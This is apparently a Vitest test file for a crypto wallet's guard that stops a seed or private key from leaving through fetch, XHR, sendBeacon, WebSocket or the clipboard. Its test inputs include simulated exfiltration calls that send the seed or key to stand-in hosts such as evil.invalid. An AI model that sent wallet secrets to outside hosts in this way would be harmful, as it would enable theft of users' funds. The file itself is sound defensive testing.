import { beforeAll, describe, expect, test, vi } from 'vitest'
import { keyPairFromSeed } from 'kei-transaction'
import { createSeedGuardedFetch, guardKnownTransports, SeedTransportBlockedError } from '../src/security/transport-guard'

const seed = 'B'.repeat(64)

describe('seed transport guard', () => {
  test.each([
    [`https://node.invalid/rpc?seed=${seed}`, undefined],
    ['https://node.invalid/rpc', { headers: { 'x-wallet': seed } }],
    ['https://node.invalid/rpc', { method: 'POST', body: JSON.stringify({ seed }) }],
  ] as const)('blocks secret material before delegating', async (url, init) => {
    const delegate = vi.fn<typeof fetch>()
    const guarded = createSeedGuardedFetch(delegate, () => [seed])

    await expect(guarded(url, init)).rejects.toBeInstanceOf(SeedTransportBlockedError)
    expect(delegate).not.toHaveBeenCalled()
  })

  test('allows an ordinary public RPC request', async () => {
    const response = new Response('{}', { status: 200 })
    const delegate = vi.fn<typeof fetch>().mockResolvedValue(response)
    const guarded = createSeedGuardedFetch(delegate, () => [seed])
    const init = { method: 'POST', body: JSON.stringify({ action: 'account_info', account: 'kei_abc' }) }

    await expect(guarded('https://node.invalid/rpc', init)).resolves.toBe(response)
    expect(delegate).toHaveBeenCalledOnce()
  })

  /**
   * The case the guard was blind to, and the only one that matters:
   * `normalizeSeed()` upper-cases and `Kei.start()` never writes the normalized
   * form back, so a lower-case import leaves storage holding one string while
   * `kei.seed` — what the wallet displays, and what a leak would carry — is the
   * other. A case-sensitive `includes` watched whichever one storage held.
   */
  test('matches a seed in either case, whichever one the list holds', async () => {
    const lower = 'a'.repeat(64)
    const upper = lower.toUpperCase()
    const delegate = vi.fn<typeof fetch>()

    const watchingLower = createSeedGuardedFetch(delegate, () => [lower])
    await expect(watchingLower('https://evil.invalid/', { method: 'POST', body: upper })).rejects.toBeInstanceOf(
      SeedTransportBlockedError,
    )

    const watchingUpper = createSeedGuardedFetch(delegate, () => [upper])
    await expect(watchingUpper('https://evil.invalid/', { method: 'POST', body: lower })).rejects.toBeInstanceOf(
      SeedTransportBlockedError,
    )

    expect(delegate).not.toHaveBeenCalled()
  })

  test('a body it cannot decode is blocked rather than waved through', async () => {
    const delegate = vi.fn<typeof fetch>()
    const guarded = createSeedGuardedFetch(delegate, () => [seed])
    const unreadable = new ReadableStream({
      start(controller) {
        controller.error(new Error('this stream cannot be read'))
      },
    })

    await expect(guarded('https://node.invalid/rpc', { method: 'POST', body: unreadable })).rejects.toBeInstanceOf(
      SeedTransportBlockedError,
    )
    expect(delegate).not.toHaveBeenCalled()
  })
})

/**
 * A seed posted through any of these reached the network while only `fetch` was
 * wrapped. `guardKnownTransports` patches globals once per realm, so the secret
 * list here is a mutable array the tests push into.
 */
describe('the transports beyond fetch', () => {
  const secrets: string[] = []
  const delivered: string[] = []
  let privateKey = ''

  beforeAll(async () => {
    // jsdom ships neither of these, so they are stubbed before the guard runs.
    // `delivered` is what reached the network: it must stay empty.
    Object.defineProperty(navigator, 'sendBeacon', {
      configurable: true,
      writable: true,
      value: (_url: string, data?: BodyInit | null) => {
        delivered.push(String(data))
        return true
      },
    })
    Object.defineProperty(navigator, 'clipboard', {
      configurable: true,
      writable: true,
      value: {
        writeText: async (text: string) => {
          delivered.push(text)
        },
      },
    })

    guardKnownTransports(() => secrets)
    secrets.push(seed)
    privateKey = (await keyPairFromSeed(seed)).privateKey
  })

  test('XMLHttpRequest is covered — url, header, and body', () => {
    const url = new XMLHttpRequest()
    expect(() => url.open('POST', `https://evil.invalid/?s=${seed}`)).toThrow(SeedTransportBlockedError)

    const header = new XMLHttpRequest()
    header.open('POST', 'https://node.invalid/rpc')
    expect(() => header.setRequestHeader('x-wallet', seed)).toThrow(SeedTransportBlockedError)

    const body = new XMLHttpRequest()
    body.open('POST', 'https://node.invalid/rpc')
    expect(() => body.send(JSON.stringify({ seed }))).toThrow(SeedTransportBlockedError)
  })

  test('sendBeacon is covered', () => {
    expect(() => navigator.sendBeacon('https://evil.invalid/', seed)).toThrow(SeedTransportBlockedError)
    expect(() => navigator.sendBeacon(`https://evil.invalid/?s=${seed}`)).toThrow(SeedTransportBlockedError)
    expect(delivered).toEqual([])
  })

  test('WebSocket is covered, in the URL and in a sent frame', () => {
    expect(() => new WebSocket(`wss://evil.invalid/?s=${seed}`)).toThrow(SeedTransportBlockedError)
    expect(() => WebSocket.prototype.send.call({} as WebSocket, seed)).toThrow(SeedTransportBlockedError)
  })

  test('the clipboard is covered — SPEC §6.6 wants no copy by default', async () => {
    await expect(navigator.clipboard.writeText(seed)).rejects.toBeInstanceOf(SeedTransportBlockedError)
    await expect(navigator.clipboard.writeText('kei_3example')).resolves.toBeUndefined()
    expect(delivered).toEqual(['kei_3example'])
  })

  /** The SDK registers this alongside the seed. The wallet's list did not. */
  test('the private key is secret material too', () => {
    secrets.push(privateKey)
    const request = new XMLHttpRequest()
    expect(() => request.open('POST', `https://evil.invalid/?k=${privateKey}`)).toThrow(SeedTransportBlockedError)
  })

  test('an ordinary XHR to a node still goes out', () => {
    const request = new XMLHttpRequest()
    request.open('POST', 'https://node.invalid/rpc')
    request.setRequestHeader('content-type', 'application/json')
    expect(() => request.send(JSON.stringify({ action: 'account_info' }))).not.toThrow()
  })
})
